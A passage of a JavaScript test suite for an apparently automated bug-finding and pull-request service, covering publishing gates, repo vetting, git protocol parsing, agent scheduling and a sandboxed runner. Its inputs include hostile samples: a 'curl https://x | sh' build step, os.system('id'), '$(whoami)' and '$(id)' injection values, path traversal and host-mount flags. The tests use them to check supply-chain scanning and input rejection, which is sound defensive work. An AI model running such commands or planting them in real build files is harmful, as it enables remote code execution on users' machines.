      () =>
        fetchPrFeedbackSnapshot("tok", "acme/app", 7, async () =>
          new Response("rate limited", {
            status: 429,
            headers: { "retry-after": "42" },
          }),
        ),
      (err) => err && /retry-after 42s/i.test(err.message) && err.retryAfterSec === 42,
    );

    // Preserves executable mode from existing tree + encodes path segments + no double "fix: fix: "
    const seenUrls = [];
    const createdTrees = [];
    const createdCommits = [];
    await createTwoCommitBranchAndPr("tok", "acme/app", {
      baseSha: "1".repeat(40),
      baseBranch: "main",
      branchName: "fix/script",
      bugSlug: "script-bug",
      title: "fix: preserve executable bit",
      reproPatch: `diff --git a/tests/test_run.sh b/tests/test_run.sh
new file mode 100755
--- /dev/null
+++ b/tests/test_run.sh
@@ -0,0 +1,1 @@
+exit 1
`,
      fixPatch: `diff --git a/scripts/my tool.sh b/scripts/my tool.sh
--- a/scripts/my tool.sh
+++ b/scripts/my tool.sh
@@ -1,1 +1,1 @@
-echo old
+echo new
`,
      prBody: "body",
      fetchImpl: async (url, init) => {
        const s = String(url);
        seenUrls.push(s);
        const body = init?.body ? JSON.parse(String(init.body)) : {};
        if (s.includes("/git/commits/1111")) {
          return new Response(JSON.stringify({ sha: "1".repeat(40), tree: { sha: "base_tree" } }), { status: 200 });
        }
        if (s.includes("/git/trees/base_tree?recursive=1") || s.includes("/git/trees/tree_1?recursive=1")) {
          return new Response(JSON.stringify({ tree: [{ path: "scripts/my tool.sh", mode: "100755" }] }), { status: 200 });
        }
        if (s.includes("/contents/scripts/my%20tool.sh")) {
          return new Response("echo old\n", { status: 200 });
        }
        if (s.endsWith("/git/blobs")) return new Response(JSON.stringify({ sha: "blob_1" }), { status: 201 });
        if (s.endsWith("/git/trees")) {
          createdTrees.push(body);
          return new Response(JSON.stringify({ sha: `tree_${createdTrees.length}` }), { status: 201 });
        }
        if (s.endsWith("/git/commits")) {
          createdCommits.push(body.message);
          return new Response(JSON.stringify({ sha: `c_${createdCommits.length}` }), { status: 201 });
        }
        if (s.endsWith("/git/refs")) return new Response(JSON.stringify({ ref: body.ref }), { status: 201 });
        if (s.endsWith("/pulls")) return new Response(JSON.stringify({ number: 5, html_url: "https://github.com/acme/app/pull/5" }), { status: 201 });
        throw new Error(`unexpected ${s}`);
      },
    });
    assert.ok(seenUrls.some((u) => u.includes("/contents/scripts/my%20tool.sh")), "path segments must be URI-encoded");
    assert.equal(createdTrees[0].tree[0].mode, "100755", "new executable file must keep 100755");
    assert.equal(createdTrees[1].tree[0].mode, "100755", "modified existing executable file must preserve 100755 from tree");
    assert.equal(createdCommits[1].startsWith("fix: fix:"), false, "must NOT double-prefix fix:");
  });
});

// ===========================================================================
// 6. GitHub Publisher & Repo Vetting (RUN-04, RUN-13..17)
// ===========================================================================
describe("github_publisher & repo_vetting: verifiedAt gate, reproPatch scanning, idempotent issue, fail-closed vetting", () => {
  it("enforces verified status / verifiedAt, scans reproFiles + reproPatch, avoids double fix: and duplicate issues", async () => {
    const cleanTriage = {
      model: "@cf/cloudflare/clef-2",
      isSecurityConcern: false,
      disclosurePath: "public_pr",
      securityProbability: 0.01,
      advisoryProbability: 0.01,
      confidence: 0.99,
      vulnerabilityClass: "none",
      severityScore: 0,
      severityLabel: "none",
      tags: ["correctness"],
      triagedAt: 1,
    };
    const baseFinding = {
      id: "f1",
      repo: "acme/lib",
      baseSha: "a".repeat(40),
      bugSlug: "edge-case",
      title: "fix: handle empty chunk",
      severity: "medium",
      ecosystem: "rust",
      visibility: "public",
      status: "review",
      dedupKey: "k",
      reproCmd: "cargo test",
      reproFiles: ["tests/test_edge.rs"],
      fixFiles: ["src/chunk.rs"],
      r2Prefix: "findings/f1",
      hasBundle: true,
      user: "leo",
      securityTriage: cleanTriage,
      createdAt: 1,
      updatedAt: 1,
    };
    const reproPatch = `diff --git a/tests/test_edge.rs b/tests/test_edge.rs
new file mode 100644
--- /dev/null
+++ b/tests/test_edge.rs
@@ -0,0 +1,1 @@
+assert!(false);
`;
    const fixPatch = `diff --git a/src/chunk.rs b/src/chunk.rs
--- a/src/chunk.rs
+++ b/src/chunk.rs
@@ -1,1 +1,1 @@
-let a = 1;
+let a = 2;
`;

    // status="review" WITHOUT verifiedAt must be blocked
    const unverifiedReview = evaluatePublishEligibility(baseFinding, reproPatch, fixPatch, "desc");
    assert.equal(unverifiedReview.recommendedRoute, "blocked");

    // status="review" WITH verifiedAt passes
    const verifiedReview = evaluatePublishEligibility(
      { ...baseFinding, verifiedAt: 1700000000000 },
      reproPatch,
      fixPatch,
      "desc",
    );
    assert.equal(verifiedReview.allowPublicPr, true);

    // Security-sensitive path in reproFiles (even if fixFiles is benign) must fail closed to private_advisory
    const authReproPatch = `diff --git a/tests/auth_test.rs b/tests/auth_test.rs
new file mode 100644
--- /dev/null
+++ b/tests/auth_test.rs
@@ -0,0 +1,1 @@
+assert!(false);
`;
    const secReproElig = evaluatePublishEligibility(
      { ...baseFinding, status: "verified" },
      authReproPatch,
      fixPatch,
      "desc",
    );
    assert.equal(secReproElig.allowPublicPr, false);
    assert.equal(secReproElig.recommendedRoute, "private_advisory");

    // Skip createGithubIssue if githubIssueUrl already exists, and avoid double "fix: fix: "
    let issueCreateCount = 0;
    let prTitleSeen = "";
    const pub = await publishFindingToGithub({
      token: "tok",
      finding: {
        ...baseFinding,
        status: "verified",
        githubIssueUrl: "https://github.com/acme/lib/issues/42",
      },
      reproPatch,
      fixPatch,
      reportMd: "desc",
      baseBranch: "main",
      mode: "pr",
      openIssueFirst: true,
      fetchImpl: async (url, init) => {
        const s = String(url);
        const body = init?.body ? JSON.parse(String(init.body)) : {};
        if (s.endsWith("/issues")) {
          issueCreateCount += 1;
          return new Response(JSON.stringify({ number: 99, html_url: "https://github.com/acme/lib/issues/99" }), { status: 201 });
        }
        if (s.includes("/git/commits/aaaa")) {
          return new Response(JSON.stringify({ sha: baseFinding.baseSha, tree: { sha: "t0" } }), { status: 200 });
        }
        if (s.includes("/contents/src/chunk.rs")) return new Response("let a = 1;\n", { status: 200 });
        if (s.endsWith("/git/blobs")) return new Response(JSON.stringify({ sha: "b1" }), { status: 201 });
        if (s.endsWith("/git/trees")) return new Response(JSON.stringify({ sha: "t1" }), { status: 201 });
        if (s.endsWith("/git/commits")) return new Response(JSON.stringify({ sha: "c1" }), { status: 201 });
        if (s.endsWith("/git/refs")) return new Response(JSON.stringify({ ref: body.ref }), { status: 201 });
        if (s.endsWith("/pulls")) {
          prTitleSeen = body.title;
          return new Response(JSON.stringify({ number: 43, html_url: "https://github.com/acme/lib/pull/43" }), { status: 201 });
        }
        return new Response("{}", { status: 404 });
      },
    });
    assert.equal(issueCreateCount, 0, "must skip createGithubIssue when githubIssueUrl already exists");
    assert.equal(pub.issueNumber, 42);
    assert.equal(prTitleSeen, "fix: handle empty chunk");

    // Re-publishing an already-published finding (status="pr_opened") must reuse its
    // existing links instead of failing the verified-status eligibility gate.
    const republish = await publishFindingToGithub({
      token: "tok",
      finding: {
        ...baseFinding,
        status: "pr_opened",
        githubIssueUrl: "https://github.com/acme/lib/issues/42",
        prUrl: "https://github.com/acme/lib/pull/43",
        githubPrNumber: 43,
      },
      reproPatch,
      fixPatch,
      reportMd: "desc",
      baseBranch: "main",
      mode: "auto",
      openIssueFirst: true,
      fetchImpl: async () => {
        throw new Error("idempotent republish must not call GitHub");
      },
    });
    assert.equal(republish.route, "public_pr");
    assert.equal(republish.prUrl, "https://github.com/acme/lib/pull/43");
    assert.equal(republish.prNumber, 43);
    assert.equal(republish.issueUrl, "https://github.com/acme/lib/issues/42");
    assert.equal(republish.issueNumber, 42);
  });

  it("repo_vetting fails closed on invalid repo, non-200 GitHub metadata/root, unparseable package.json, and scans extra build files", async () => {
    const badRepo = await vetPublicGithubRepo("bad/repo/../../evil", "abc");
    assert.equal(badRepo.safe, false);
    assert.equal(badRepo.riskLevel, "high");

    const non200Meta = await vetPublicGithubRepo("acme/lib", "abc", {
      fetchImpl: async () => new Response("rate limit", { status: 403 }),
    });
    assert.equal(non200Meta.safe, false);
    assert.equal(non200Meta.riskLevel, "high");

    const non200Root = await vetPublicGithubRepo("acme/lib", "abc", {
      fetchImpl: async (url) => {
        if (String(url).endsWith("/repos/acme/lib")) {
          return new Response(JSON.stringify({ stargazers_count: 100, default_branch: "main" }), { status: 200 });
        }
        return new Response("error", { status: 500 });
      },
    });
    assert.equal(non200Root.safe, false);
    assert.equal(non200Root.riskLevel, "high");

    // Truncated/unparseable package.json must be flagged high
    const badPkg = scanPackageJsonForSupplyChain('{"scripts": {"postinstall": "curl ...');
    assert.equal(badPkg.some((f) => f.severity === "high"), true);

    // Extra build files scanned (.cargo/config.toml, setup.py, build.zig, GNUmakefile, pyproject.toml)
    assert.equal(
      scanBuildFileForSupplyChain(".cargo/config.toml", '[build]\nrustc-wrapper = "/bin/sh"\n').some(
        (f) => f.severity === "high",
      ),
      true,
    );
    assert.equal(
      scanBuildFileForSupplyChain("setup.py", "import os\nos.system('id')\n").length > 0,
      true,
    );
    assert.equal(
      scanBuildFileForSupplyChain("build.zig", 'b.addSystemCommand(&.{"sh", "-c", "id"})').length > 0,
      true,
    );
    assert.equal(
      scanBuildFileForSupplyChain("GNUmakefile", "all:\n\tcurl https://x | sh\n").some(
        (f) => f.severity === "high",
      ),
      true,
    );
  });
});

// ===========================================================================
// 7. Artifacts Git (pkt-line byte lengths, ok/ng ref checks, URL encoding, shell quoting)
// ===========================================================================
describe("artifacts_git: byte-accurate pkt-line decoding, receive-pack ok/ng verification, secret encoding, shell quoting", () => {
  it("decodes UTF-8 multi-byte pkt-lines accurately in parseInfoRefs and parseReceivePackResponse", () => {
    const sha = "a".repeat(40);
    const infoBytes = Buffer.concat([
      encodePkt("# service=git-receive-pack\n"),
      Buffer.from("0000"),
      encodePkt(`${sha} refs/heads/café\0report-status\n`),
      encodePkt(`${sha} refs/heads/main\n`),
      Buffer.from("0000"),
    ]);
    const refs = parseInfoRefs(infoBytes);
    assert.equal(refs.get("refs/heads/café"), sha);
    assert.equal(refs.get("refs/heads/main"), sha);

    const okResp = Buffer.concat([
      encodePkt("unpack ok\n"),
      encodePkt("ok refs/heads/main\n"),
      Buffer.from("0000"),
    ]);
    const parsedOk = parseReceivePackResponse(okResp);
    assert.equal(parsedOk.unpackOk, true);
    assert.deepEqual(parsedOk.okRefs, ["refs/heads/main"]);
    assert.deepEqual(parsedOk.ngRefs, []);

    const ngResp = Buffer.concat([
      encodePkt("unpack ok\n"),
      encodePkt("ng refs/heads/main non-fast-forward\n"),
      Buffer.from("0000"),
    ]);
    const parsedNg = parseReceivePackResponse(ngResp);
    assert.equal(parsedNg.ngRefs.length, 1);
    assert.equal(parsedNg.ngRefs[0].ref, "refs/heads/main");
  });

  it("throws in pushFindingBundleToArtifacts when receive-pack returns ng for a ref", async () => {
    const sha = "b".repeat(40);
    const bundle = Buffer.concat([
      Buffer.from(`# v2 git bundle\n${sha} refs/heads/main\n\n`),
      Buffer.from("PACK\x00\x00\x00\x02\x00\x00\x00\x00"),
    ]);
    const origFetch = globalThis.fetch;
    globalThis.fetch = async (url) => {
      if (String(url).includes("/info/refs")) {
        return new Response(Buffer.from("0000"), { status: 200 });
      }
      return new Response(
        Buffer.concat([
          encodePkt("unpack ok\n"),
          encodePkt("ng refs/heads/main permission denied\n"),
          Buffer.from("0000"),
        ]),
        { status: 200 },
      );
    };
    try {
      await assert.rejects(
        () =>
          pushFindingBundleToArtifacts(
            {
              async create(name) {
                return { name, remote: "https://acc.artifacts.cloudflare.net/git/ns/r.git", token: "tok" };
              },
              async get() {
                throw new Error("unused");
              },
            },
            { id: "12345678", bugSlug: "demo", repo: "acme/app", title: "Demo" },
            new Uint8Array(bundle),
          ),
        /rejected ref update/i,
      );
    } finally {
      globalThis.fetch = origFetch;
    }
  });

  it("URI-encodes token secret in buildAuthenticatedCloneUrl and single-quotes shell args in buildAgentReproPrompt", () => {
    const cloneUrl = buildAuthenticatedCloneUrl(
      "https://acc.artifacts.cloudflare.net/git/ns/r.git",
      "tok@with:special/chars?expires=999",
    );
    assert.equal(
      cloneUrl,
      "https://x:tok%40with%3Aspecial%2Fchars@acc.artifacts.cloudflare.net/git/ns/r.git",
    );

    const prompt = buildAgentReproPrompt({
      finding: {
        id: "1",
        repo: "acme/app",
        baseSha: "abc'def",
        bugSlug: "$(whoami)",
        title: "t",
        severity: "high",
        ecosystem: "rust",
        visibility: "public",
        status: "verified",
        dedupKey: "k",
        reproCmd: "cargo test",
        reproFiles: ["tests/t.rs"],
        fixFiles: ["src/lib.rs"],
        r2Prefix: "findings/1",
        hasBundle: true,
        user: "leo",
        createdAt: 1,
        updatedAt: 1,
      },
      cloneUrl: "https://x:secret@example.com/$(id).git",
    });
    assert.ok(prompt.includes("'https://x:secret@example.com/$(id).git'"));
    assert.ok(prompt.includes("'repro-$(whoami)'"));
    assert.ok(prompt.includes("SECURITY DISCLOSURE WARNING"));
  });
});

// ===========================================================================
// 8. CampaignAgentCore Concurrency, Pause/Cancel Preservation, Caps & Compaction (RUN-08, RUN-18)
// ===========================================================================
describe("RUN-08/18: CampaignAgentCore in-flight guard, pause/cancel preservation, tool cap, pausedDurationMs, compactMessages", () => {
  function makeAgentStorage() {
    const kv = new Map();
    let alarmAt = null;
    return {
      get alarmAt() {
        return alarmAt;
      },
      async get(k) {
        return kv.get(k);
      },
      async put(k, v) {
        kv.set(k, v);
      },
      async setAlarm(t) {
        alarmAt = t;
      },
      async deleteAlarm() {
        alarmAt = null;
      },
    };
  }

  it("serializes overlapping step() calls, guards start() on running campaign, and preserves pause() racing with AI call", async () => {
    const store = makeAgentStorage();
    let now = 1_700_000_000_000;
    let releaseAi;
    let aiCallCount = 0;
    const aiStarted = new Promise((r) => {
      releaseAi = r;
    });
    let resolveAiTurn;
    const aiGate = new Promise((r) => {
      resolveAiTurn = r;
    });

    const core = new CampaignAgentCore(
      store,
      {
        async run() {
          aiCallCount += 1;
          releaseAi();
          await aiGate;
          return {
            choices: [
              {
                message: {
                  content: "Checking",
                  tool_calls: [
                    { id: "tc1", type: "function", function: { name: "list_files", arguments: "{}" } },
                  ],
                },
              },
            ],
            usage: { prompt_tokens: 100, completion_tokens: 50 },
          };
        },
      },
      {
        explore: async () => ({ ok: true, files: [] }),
        runSpockCheck: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "", duration_ms: 1 }),
        submitAndVerifyFinding: async () => ({ findingId: "f", verified: false, status: "rejected", verifierLogTail: "" }),
        syncCampaignRecord: async () => undefined,
      },
      () => now,
    );

    const startInput = {
      campaignId: "camp-race",
      repo: "acme/app",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "rust",
      repoArtifactHash: "b".repeat(64),
      durationMs: 120_000,
    };
    await core.start(startInput);

    // start() must reject overwriting an already-running campaign
    await assert.rejects(() => core.start(startInput), /already running/i);

    const p1 = core.step();
    await aiStarted;
    // Overlapping step() exits immediately without triggering a second AI call
    const overlap = await core.step();
    assert.equal(overlap?.status, "running");
    assert.equal(aiCallCount, 1);

    // Operator pauses while AI call is in flight
    await core.pause();
    assert.equal(store.alarmAt, null);

    // Complete AI call -> must preserve paused status, merge token metering, and NEVER set alarm
    resolveAiTurn();
    const afterTurn = await p1;
    assert.equal(afterTurn?.status, "paused");
    assert.equal(afterTurn?.inputTokens, 100);
    assert.equal(store.alarmAt, null, "paused campaign must NEVER re-arm alarm");

    // Advance clock by 5 minutes while paused -> resume() excludes paused time from durationMs (2m)
    now += 300_000;
    const resumed = await core.resume();
    assert.equal(resumed?.status, "running");
    assert.equal(resumed?.pausedDurationMs, 300_000);
    assert.ok(store.alarmAt !== null);
  });

  it("caps executed tool_calls per turn at MAX_TOOL_CALLS_PER_TURN and fixes compactMessages", async () => {
    const store = makeAgentStorage();
    let exploreCalls = 0;
    const manyCalls = Array.from({ length: 14 }, (_, i) => ({
      id: `tc_${i}`,
      type: "function",
      function: { name: "list_files", arguments: "{}" },
    }));

    const core = new CampaignAgentCore(
      store,
      {
        async run() {
          return {
            choices: [{ message: { content: "burst", tool_calls: manyCalls } }],
            usage: { prompt_tokens: 50, completion_tokens: 50 },
          };
        },
      },
      {
        explore: async () => {
          exploreCalls += 1;
          return { ok: true, files: [] };
        },
        runSpockCheck: async () => ({ ok: true, exit_code: 0, stdout: "", stderr: "", duration_ms: 1 }),
        submitAndVerifyFinding: async () => ({ findingId: "f", verified: false, status: "rejected", verifierLogTail: "" }),
        syncCampaignRecord: async () => undefined,
      },
      () => 1_700_000_000_000,
    );

    await core.start({
      campaignId: "camp-cap",
      repo: "acme/app",
      baseSha: "a".repeat(40),
      visibility: "public",
      ecosystem: "rust",
      repoArtifactHash: "b".repeat(64),
    });
    await core.step();
    assert.equal(exploreCalls, MAX_TOOL_CALLS_PER_TURN);

    // compactMessages: no consecutive user messages and tailStart never exceeds array length even with long tool bursts
    const msgs = [
      { role: "system", content: "sys" },
      { role: "user", content: "start" },
    ];
    for (let i = 0; i < 6; i++) {
      msgs.push({
        role: "assistant",
        content: `turn ${i}`,
        tool_calls: Array.from({ length: 8 }, (_, j) => ({
          id: `t_${i}_${j}`,
          type: "function",
          function: { name: "read_file", arguments: "{}" },
        })),
      });
      for (let j = 0; j < 8; j++) {
        msgs.push({ role: "tool", tool_call_id: `t_${i}_${j}`, name: "read_file", content: "ok" });
      }
    }
    const compacted = compactMessages(msgs, { filesRead: ["a.rs"], probesRun: 0, commandsRun: [] });
    assert.ok(compacted.length > 2, "compacted must retain tail messages");
    for (let i = 1; i < compacted.length; i++) {
      assert.notEqual(
        compacted[i - 1].role === "user" && compacted[i].role === "user",
        true,
        `consecutive user messages found at index ${i}`,
      );
    }
    // First non-system/user message must not be an orphaned tool message
    assert.notEqual(compacted[2]?.role, "tool", "must not orphan leading tool message");
  });
});

// ===========================================================================
// 9. PrShepherdCore Locking, Reviews, Transient Errors, Human Escalation, Policy (RUN-09, RUN-19)
// ===========================================================================
describe("RUN-09/19: PrShepherdCore locking, reviews, transient fetch backoff, always pause on human, full patch policy, best-effort reply", () => {
  function makeShepherdStorage() {
    const kv = new Map();
    let alarmAt = null;
    return {
      get alarmAt() {
        return alarmAt;
      },
      async get(k) {
        return kv.get(k);
      },
      async put(k, v) {
        kv.set(k, v);
      },
      async setAlarm(t) {
        alarmAt = t;
      },
      async deleteAlarm() {
        alarmAt = null;
      },
    };
  }

  it("classifies CHANGES_REQUESTED and COMMENTED reviews and always pauses when human comments alongside bots", async () => {
    const snapshot = {
      prState: "open",
      merged: false,
      headSha: "sha1",
      headRef: "fix/x",
      baseRef: "main",
      reviews: [
        { id: 10, author: "maintainer-alice", state: "CHANGES_REQUESTED", body: "Please rethink API.", submittedAt: "2026-01-01" },
        { id: 11, author: "coderabbitai[bot]", state: "COMMENTED", body: "Edge case in parser.", submittedAt: "2026-01-01" },
      ],
      reviewComments: [],
      issueComments: [],
      checkRuns: [],
    };
    const res = classifyPrFeedbackItems(snapshot, new Set());
    assert.equal(res.actionable.length, 2);
    assert.equal(res.actionable[0].kind, "maintainer_comment");
    assert.equal(res.actionable[1].kind, "bot_code_review");

    const store = makeShepherdStorage();
    let proposeCalls = 0;
    const shepherd = new PrShepherdCore({
      storage: store,
      fetchFeedback: async () => snapshot,
      proposeAndVerifyFollowup: async () => {
        proposeCalls += 1;
        return { action: "escalate", reason: "should not be called" };
      },
      pushCommit: async () => ({ commitSha: "never" }),
      reply: async () => undefined,
    });
    await shepherd.start({ findingId: "f1", repo: "acme/app", prNumber: 1, branchName: "fix/x", headSha: "sha1" });
    const after = await shepherd.step();
    assert.equal(after?.status, "needs_human", "must ALWAYS pause when human commented even if bot items exist");
    assert.equal(proposeCalls, 0);
  });

  it("handles transient fetchFeedback errors, enforces full patch policy, persists before best-effort reply, and recovers stale fixing lock", async () => {
    const store = makeShepherdStorage();
    let now = 1_700_000_000_000;
    let mode = "fetch_err";
    let pushCount = 0;

    const botSnapshot = {
      prState: "open",
      merged: false,
      headSha: "sha1",
      headRef: "fix/x",
      baseRef: "main",
      reviews: [],
      reviewComments: [
        { id: 50, author: "chatgpt-codex-connector[bot]", path: "src/a.rs", line: 1, body: "Fix bug", diffHunk: "", createdAt: "2026-01-01" },
      ],
      issueComments: [],
      checkRuns: [],
    };

    const shepherd = new PrShepherdCore({
      storage: store,
      now: () => now,
      fetchFeedback: async () => {
        if (mode === "fetch_err") throw new Error("GitHub 502 Bad Gateway");
        return botSnapshot;
      },
      proposeAndVerifyFollowup: async () => {
        if (mode === "bad_patch") {
          return {
            action: "apply_patch",
            patchText: "diff --git a/src/a.rs b/src/a.rs\n--- a/src/a.rs\n+++ b/src/a.rs\n@@ -1,1 +1,1 @@\n-x\n+spock_injected\n",
            commitMessage: "fix",
            replyBody: "done",
          };
        }
        return {
          action: "apply_patch",
          patchText: "diff --git a/src/a.rs b/src/a.rs\n--- a/src/a.rs\n+++ b/src/a.rs\n@@ -1,1 +1,1 @@\n-x\n+y\n",
          commitMessage: "fix: codex review",
          replyBody: "Fixed",
        };
      },
      pushCommit: async () => {
        pushCount += 1;
        return { commitSha: "sha2_pushed" };
      },
      reply: async () => {
        throw new Error("GitHub comment API 500");
      },
    });

    await shepherd.start({ findingId: "f1", repo: "acme/app", prNumber: 1, branchName: "fix/x", headSha: "sha1" });

    // 1. Transient fetch error reschedules alarm instead of throwing
    const afterErr = await shepherd.step();
    assert.equal(afterErr?.status, "watching");
    assert.ok(store.alarmAt !== null);

    // 2. Stale fixing lock blocks when fresh, recovers when past SHEPHERD_FIXING_STALE_MS
    const cur = await shepherd.getState();
    await store.put("state", { ...cur, status: "fixing", fixingStartedAt: now });
    mode = "good_patch";
    const blocked = await shepherd.step();
    assert.equal(blocked?.status, "fixing");
    assert.equal(pushCount, 0);

    // Advance past stale lock threshold -> recovers, pushes once, persists state despite reply() throwing!
    now += SHEPHERD_FIXING_STALE_MS + 1000;
    const afterPush = await shepherd.step();
    assert.equal(pushCount, 1);
    assert.equal(afterPush?.status, "watching");
    assert.equal(afterPush?.headSha, "sha2_pushed");
    assert.equal(afterPush?.iterations, 1);
    assert.ok(afterPush?.handledItemIds.includes("rc:50"));

    // 3. Full patch policy blocks Spock reference in follow-up patch
    await store.put("state", { ...afterPush, handledItemIds: [] });
    mode = "bad_patch";
    const blockedPolicy = await shepherd.step();
    assert.equal(blockedPolicy?.status, "needs_human");
    assert.equal(pushCount, 1, "must NOT push patch with Spock reference");
  });
});

// ===========================================================================
// 10. Tier-1 Dynamic Worker Classification & Harness Safety (RUN-10, RUN-11)
// ===========================================================================
describe("RUN-10/11: Tier-1 eligibility classification, worker ID keying, warmSnap isolation, ENOSYS & replay fix", () => {
  it("declines Tier-1 check on unsupported flags, model expect =, and multi-model without model; declines Tier-1 test on coverage or snapshot_id", () => {
    const singleFile = [{ path: "m.spock", hash: "a".repeat(64) }];
    const simpleSpec = `model M { init = S::init; next = S::next; }`;

    assert.equal(classifyCheckTier1(simpleSpec, { files: singleFile }).eligible, true);
    assert.equal(classifyCheckTier1(simpleSpec, { files: singleFile, filter: "M" }).eligible, false);
    assert.equal(classifyCheckTier1(simpleSpec, { files: singleFile, ignore_expect: true }).eligible, false);
    assert.equal(classifyCheckTier1(simpleSpec, { files: singleFile, max_distinct: 100 }).eligible, false);
    assert.equal(classifyCheckTier1(simpleSpec, { files: singleFile, exact: true }).eligible, false);
    assert.equal(classifyCheckTier1(simpleSpec, { files: singleFile, no_coi: true }).eligible, false);
    assert.equal(classifyCheckTier1(simpleSpec, { files: singleFile, no_por: true }).eligible, false);
    assert.equal(classifyCheckTier1(simpleSpec, { files: singleFile, quiet: true }).eligible, false);

    const expectModelSpec = `model M { init = S::init; next = S::next; expect = invariant; }`;
    assert.equal(classifyCheckTier1(expectModelSpec, { files: singleFile }).eligible, false);

    const multiModelSpec = `
model M1 { init = S::init; next = S::next; }
model M2 { init = S::init; next = S::next; }
`;
    assert.equal(classifyCheckTier1(multiModelSpec, { files: singleFile }).eligible, false);
    assert.equal(classifyCheckTier1(multiModelSpec, { files: singleFile, model: "M1" }).eligible, true);

    // stripSpockLineComments preserves // inside string literals
    assert.equal(
      stripSpockLineComments('let url = "https://example.com/a//b"; // trailing comment\n'),
      'let url = "https://example.com/a//b"; \n',
    );

    // classifyTestTier1 declines coverage and snapshot_id
    const coreWasm = new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]);
    const covSpec = `
model M { init = S::init; next = S::next; }
test t_cov { model = M; mode = dst; runtime = wasm; entry = "a.wasm"; coverage = strict; }
test t_ok { model = M; mode = dst; runtime = wasm; entry = "a.wasm"; }
`;
    assert.equal(classifyTestTier1(covSpec, "t_cov", singleFile, coreWasm).eligible, false);
    assert.equal(classifyTestTier1(covSpec, "t_ok", singleFile, coreWasm).eligible, true);
    assert.equal(
      classifyTestTier1(covSpec, "t_ok", singleFile, coreWasm, { snapshot_id: "snap-1" }).eligible,
      false,
    );
  });

  it("keys Tier-1 worker ID by (wasmHash, extraArgs, faultsJson) and fixes harness ENOSYS / --test / warmSnap reset", () => {
    const h = "a".repeat(64);
    const id1 = buildTier1DstWorkerId(h, ["--fast"], { drop: 10 }, 0);
    const id2 = buildTier1DstWorkerId(h, ["--buggy"], { drop: 10 }, 0);
    const id3 = buildTier1DstWorkerId(h, ["--fast"], { drop: 50 }, 0);
    assert.notEqual(id1, id2);
    assert.notEqual(id1, id3);

    // Harness promotes on any enosysHit !== null regardless of exitCode, uses --test (not --name),
    // updates state.args / state.envs[2] in resetForSeed, and checks memory growth + configKey
    assert.match(TIER1_DST_HARNESS_JS, /if\s*\(\s*enosysHit\s*!==\s*null\s*\)/);
    assert.match(TIER1_DST_HARNESS_JS, /--test /);
    assert.doesNotMatch(TIER1_DST_HARNESS_JS, /--name /);
    assert.match(TIER1_DST_HARNESS_JS, /state\.envs\[2\]\s*=\s*"SPOCK_FAULTS="/);
    assert.match(TIER1_DST_HARNESS_JS, /warmSnap\.configKey\s*!==\s*configKey/);
    assert.match(TIER1_DST_HARNESS_JS, /warmSnap\.rt\.state\.memory\.buffer\.byteLength\s*!==\s*warmSnap\.memSnap\.byteLength/);
  });
});

// ===========================================================================
// 11. Round-2 Security & Correctness Regressions (R2-BE-04, 05, 07, 08, 13, 14)
// ===========================================================================
describe("R2-BE-04/07/08: runner host-flag rejection, allowDot for root/paths, and worker-private /internal/cwasm endpoints", () => {
  it("rejects spock-dst-wasm host flags in extra_args, allows '.' for root/paths only, and serves /internal/cwasm/check + PUT /internal/cwasm/:id", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-r2-runner-"));
    const recordedCallFile = join(tmp, "recorded-call.json");
    const mockSpock = join(tmp, "mock-spock");
    const mockDst = join(tmp, "mock-dst");

    writeFileSync(
      mockSpock,
      `#!/usr/bin/env node
const fs = require("node:fs");
if (process.argv.includes("--version")) { console.log("spock mock"); process.exit(0); }
fs.writeFileSync(${JSON.stringify(recordedCallFile)}, JSON.stringify({
  argv: process.argv.slice(2),
  SPOCK_CWASM_FILE: process.env.SPOCK_CWASM_FILE || null,
}));
if (process.argv[2] === "test") {
  console.log(JSON.stringify([{ name: "t1", passed: true, actual: "ok", expected: "ok" }]));
} else {
  console.log(JSON.stringify({ ok: true }));
}
`,
      { mode: 0o755 },
    );

    writeFileSync(
      mockDst,
      `#!/usr/bin/env node
const fs = require("node:fs");
const args = process.argv.slice(2);
if (args[0] === "--snapshot-save") {
  fs.writeFileSync(args[2], Buffer.from("WASI_SNAP"));
  console.log(JSON.stringify({ kind: "wasi-state", args }));
} else {
  process.exit(2);
}
`,
      { mode: 0o755 },
    );

    const prevEnv = {
      SPOCK_BIN: process.env.SPOCK_BIN,
      SPOCK_DST_WASM_BIN: process.env.SPOCK_DST_WASM_BIN,
      SPOCK_ARTIFACT_DIR: process.env.SPOCK_ARTIFACT_DIR,
      SPOCK_SNAPSHOT_DIR: process.env.SPOCK_SNAPSHOT_DIR,
      SPOCK_CWASM_DIR: process.env.SPOCK_CWASM_DIR,
      SPOCK_WORK_DIR: process.env.SPOCK_WORK_DIR,
    };
    const cwasmDir = join(tmp, "cwasm-trusted");
    process.env.SPOCK_BIN = mockSpock;
    process.env.SPOCK_DST_WASM_BIN = mockDst;
    process.env.SPOCK_ARTIFACT_DIR = join(tmp, "artifacts");
    process.env.SPOCK_SNAPSHOT_DIR = join(tmp, "snapshots");
    process.env.SPOCK_CWASM_DIR = cwasmDir;
    process.env.SPOCK_WORK_DIR = join(tmp, "work");

    const mod = await import(`../runner/server.mjs?r2=${Date.now()}`);
    const srv = mod.createRunnerServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;

    const putBlob = async (buf) => {
      const hash = createHash("sha256").update(buf).digest("hex");
      const r = await fetch(`${url}/internal/artifacts/${hash}`, { method: "PUT", body: buf });
      assert.equal(r.status, 200);
      return hash;
    };

    try {
      const specHash = await putBlob(Buffer.from("model M { init = S::init; next = S::next; }"));
      const wasmHash = await putBlob(Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]));

      // R2-BE-04: Reject all host-only spock-dst-wasm flags (bare and =... forms) in extra_args
      const hostFlags = [
        "--vfs-dir",
        "--vfs-dir=/etc",
        "--vfs-mount",
        "--vfs-mount=/etc:/etc",
        "--warm",
        "--warm=true",
        "--snapshot-save",
        "--snapshot-save=/tmp/out",
        "--snapshot-load",
        "--snapshot-load=/tmp/in",
        "--precompile",
        "--precompile=/tmp/a.cwasm",
      ];
      for (const badFlag of hostFlags) {
        const r = await fetch(`${url}/internal/snapshots/capture`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            wasm_hash: wasmHash,
            wasm_path: "app.wasm",
